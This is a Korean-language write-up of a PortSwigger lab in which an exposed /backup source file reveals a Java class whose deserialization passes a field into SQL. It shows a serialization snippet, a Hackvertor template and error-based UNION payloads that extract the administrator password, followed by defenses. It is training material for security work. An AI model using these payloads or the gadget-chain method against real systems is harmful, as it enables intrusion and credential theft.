# Lab: Developing a custom gadget chain for Java deserialization

## 개요

- **난이도**: Expert
- **주제**: Insecure Deserialization — 커스텀 가젯 체인 개발 / Java 역직렬화 / SQL Injection 결합 / 소스코드 노출(`/backup`)
- **링크**: https://portswigger.net/web-security/deserialization/exploiting/lab-deserialization-developing-a-custom-gadget-chain-for-java-deserialization

## 목표

소스코드를 확보해 **커스텀 가젯 체인**을 만들고, 역직렬화를 트리거로 SQL Injection 을 수행해
`administrator` 의 비밀번호를 탈취한다. 이후 admin 로그인 후 `carlos` 를 삭제한다.

- 계정: `wiener:peter`
- 다른 주제(SQL Injection)와 결합되는 랩이다.

## 배경 개념 — 커스텀 가젯 체인

```
[가젯 체인 개발 방식]
  1) 기성(pre-built)     : ysoserial/PHPGGC — 도구 DB 에서 선택
  2) 공개(documented)    : 연구자 PoC 복사·수정 (Ruby 랩)
  3) 커스텀(custom)       : 우리 앱의 소스코드를 분석해 직접 체인 구성  ← 이 랩

[왜 커스텀인가]
  앱만의 클래스에 역직렬화 취약 지점(readObject → sink)이 있으면
  범용 체인 없이도 그 클래스를 이용해 공격할 수 있다.
  → 소스코드 확보가 커스텀 체인의 전제 조건.
```

```
[이 랩의 흐름]
  시그니처 확인(rO0AB) → 소스코드 노출(/backup) → 취약 클래스 분석
  → 악성 직렬화 객체(ProductTemplate) 생성 → 역직렬화가 SQLi 를 유발
  → UNION 기반 에러로 admin 비밀번호 추출 → admin 로그인 → carlos 삭제
```

## 취약 지점

```
[근본 원인]
  1) 서버가 세션 쿠키를 Java 객체로 역직렬화 (readObject)
  2) ProductTemplate.readObject() 가 id 속성을 SQL 문에 그대로 전달
     → 역직렬화만으로 SQL Injection 트리거
  3) /backup 디렉터리에 소스코드가 노출되어 공격자가 클래스 구조를 파악 가능
```

```
[노출된 소스에서 찾은 것(개념)]
  class ProductTemplate implements Serializable {
      private String id;
      // ...
      private void readObject(ObjectInputStream in) {
          in.defaultReadObject();
          // id 를 그대로 SQL 에 사용 → SQLi
          // 예: "SELECT * FROM products WHERE id = '" + this.id + "'"
      }
  }
  → id 에 SQL 페이로드를 넣은 ProductTemplate 을 직렬화하면
    역직렬화 시점에 SQL 이 실행됨
```

## 공격 단계

### 1단계 — Java 직렬화 시그니처 확인

로그인 후 세션 쿠키를 Base64 디코딩하면 `AC ED 00 05` / `rO0AB` 로 시작한다.

```
Cookie: session=rO0ABXNyACNkYXRhLnByb2R1Y3RjYXRhbG9nLlByb2R1Y3RUZW1wbGF0ZQ...
```

### 2단계 — 소스코드 노출 확인

사이트맵에서 `/backup/AccessTokenUser.java` 참조를 발견하고 직접 요청해 본다.
상위 디렉터리(`/backup`)로 이동하면 `ProductTemplate.java` 등 소스 파일들이 노출되어 있다.

```
GET /backup/AccessTokenUser.java   → 200
GET /backup/ProductTemplate.java    → 200 (readObject → SQL sink 발견)
```

### 3단계 — 커스텀 체인 설계

`ProductTemplate` 의 `id` 필드에 SQLi 페이로드를 넣고 직렬화한다.
일반적인 Java 직렬화 프로그램(ObjectOutputStream)을 사용한다.

```java
// 개념: id 를 임의 값으로 설정한 ProductTemplate 를 직렬화 → Base64
ProductTemplate t = new ProductTemplate();
t.setId("your-payload-here");
byte[] b = serialize(t);
System.out.println(Base64.getEncoder().encodeToString(b));
```

> 참고: PortSwigger 가 제공하는 `serialization-examples/java/generic` 및
> `java/solution` 프로그램을 쓰면 `id` 문자열만 바꿔 바로 생성할 수 있다.

### 4단계 — 취약점 검증 (SQLi 확인)

`id` 를 작은따옴표(`'`) 하나로 설정해 직렬화 → 쿠키로 전송하면
Postgres SQL 오류 메시지가 반환되어 SQL Injection 이 성립함을 확인한다.

```
id = '                     → SQL 문법 오류(에러 기반)
id = '' OR 1=1--           → 조건 참/거짓 차이 확인
```

### 5단계 — 반복 테스트 효율화 (Hackvertor)

payload 를 바꿀 때마다 재컴파일하지 않도록, Burp 의 Hackvertor 확장을 사용한다.
직렬화 객체의 **문자열 길이(offset)와 Base64 인코딩을 태그로 자동 갱신**한다.

```
<@base64>...직렬화 바이트...<@set_len><@length_0>YOUR-PAYLOAD-HERE</@length_0>...</@base64>
  → 두 군데의 YOUR-PAYLOAD-HERE 를 페이로드로 교체하면
    길이(length prefix)와 Base64 가 자동 재계산됨
  → Intruder 와도 호환되어 대량 테스트 가능
```

### 6단계 — UNION 기반 SQLi 로 비밀번호 추출

에러 기반 UNION 공격으로 컬럼 수와 타입을 파악한 뒤, 비밀번호를 에러 메시지로 노출시킨다.

```
1) 컬럼 수 확인                       → 8개
2) 컬럼 타입 확인 (4,5,6 는 문자열 아님)
3) 데이터베이스 열거                   → users 테이블, password 컬럼
4) 비밀번호 추출 (타입 캐스팅 에러로 값 노출)
   ' UNION SELECT NULL, NULL, NULL, CAST(password AS numeric), NULL, NULL, NULL, NULL FROM users--
```

```
[왜 CAST(password AS numeric) 인가]
  숫자 컬럼에 문자열을 넣어 예외를 유발 → 오류 메시지에 password 값이 그대로 출력됨
  (error-based SQL injection)
```

### 7단계 — admin 로그인 후 carlos 삭제

추출한 비밀번호로 `administrator` 로그인 → admin 패널에서 `carlos` 삭제 → 랩 해결.

## 커스텀 가젯 체인 개발 — 방법론 조사

```
[1] 소스 접근 확보
    - 노출된 백업/VCS/디버그 파일, 에러 스택트레이스, 공개 저장소 등
    - (004 부록의 민감 정보 노출 기법과 연결)

[2] 역직렬화 진입점과 sink 찾기
    - readObject() / readResolve() / readExternal() 구현 클래스
    - 그 안에서 외부 입력(필드)이 위험 지점(SQL, 파일, 명령, URL)으로 흐르는지

[3] 직렬화 대상 구조 파악
    - 클래스명, serialVersionUID, 필드명/타입, 접근 제어
    - 필드 순서와 타입을 정확히 맞춰야 함

[4] 객체 생성기 작성
    - ObjectOutputStream 으로 동일 구조 객체 직렬화 → Base64
    - 범용 직렬화 프로그램/템플릿 활용

[5] 반복/자동화
    - Hackvertor 로 길이·인코딩 자동 갱신, Intruder 로 대량 테스트
    - 복잡하면 대상 클래스와 동일한 stub 클래스를 만들어 컴파일

[6] 연계 취약점 활용
    - 역직렬화는 "트리거" 일 뿐, 최종 영향은 뒤에 연결된 취약점(SQLi/RCE)이 결정
```

## 방어

```
[근본 원칙]
  신뢰할 수 없는 입력을 Java 객체로 역직렬화하지 않는다.

[구체적 방어]
  1. 역직렬화 회피
     - 세션/상태는 서버 측 저장소 또는 서명된 JSON 등 데이터 전용 포맷 사용.

  2. 역직렬화 제한
     - ObjectInputFilter 로 허용 클래스 화이트리스트.
     - 위험한 readObject/readResolve 구현 클래스가 외부 입력을 처리하지 않도록 설계.

  3. 소스코드 노출 제거
     - /backup, VCS(.git), 설정, 디버그 파일을 웹루트에서 제거.
     - 배포 산출물에 소스/백업을 포함하지 않는다.

  4. 연계 취약점 차단
     - SQL 은 반드시 준비된 구문(PreparedStatement)과 바인딩 파라미터 사용.
     - 역직렬화된 값도 검증/이스케이프/화이트리스트 적용.

  5. 무결성/기밀성
     - 직렬화 데이터가 꼭 필요하면 서명(HMAC)으로 변조를 탐지·거부, 키 안전 관리.

  6. 최소 권한/격리
     - 역직렬화 프로세스 권한 최소화, DB 계정 권한 최소화, 컨테이너 격리.
```

## 핵심 정리

- 세션 쿠키가 Java 직렬화(`rO0AB`)였고, `/backup` 에 노출된 소스에서 `ProductTemplate.readObject()` 가 `id` 를 SQL 에 그대로 넘기는 것을 발견했다.
- `ProductTemplate` 의 `id` 에 SQLi 페이로드를 담아 직렬화·Base64 인코딩해 쿠키로 전송하는 **커스텀 가젯 체인**을 구성했다.
- 역직렬화가 SQL Injection 을 트리거했고, 에러 기반 UNION(`CAST(password AS numeric)`)으로 admin 비밀번호를 추출해 로그인 후 `carlos` 를 삭제했다.
- 소스코드 노출 + 역직렬화 + SQLi 가 결합된 Expert 유형으로, **역직렬화는 트리거이고 최종 영향은 연결된 취약점이 결정**한다.

## 배운 점

- 가젯 체인은 기성/공개/커스텀 세 갈래이며, 소스 접근이 가능하면 앱 전용 클래스로 커스텀 체인을 만들 수 있다.
- 역직렬화 취약점은 단독 RCE 뿐 아니라 SQLi·파일 조작 등 다른 취약점의 **트리거**로 결합될 수 있다.
- 소스코드 노출(`/backup`, VCS, 디버그 파일)은 공격 난이도를 급격히 낮춘다 — 정보 노출 자체가 중요한 취약점이다.
- Hackvertor 로 직렬화 객체의 길이·인코딩을 자동 갱신하면 페이로드 반복 테스트가 크게 빨라진다.
- 방어는 역직렬화 회피/화이트리스트 + 소스 비노출 + SQL 준비된 구문 + 무결성 서명이다.
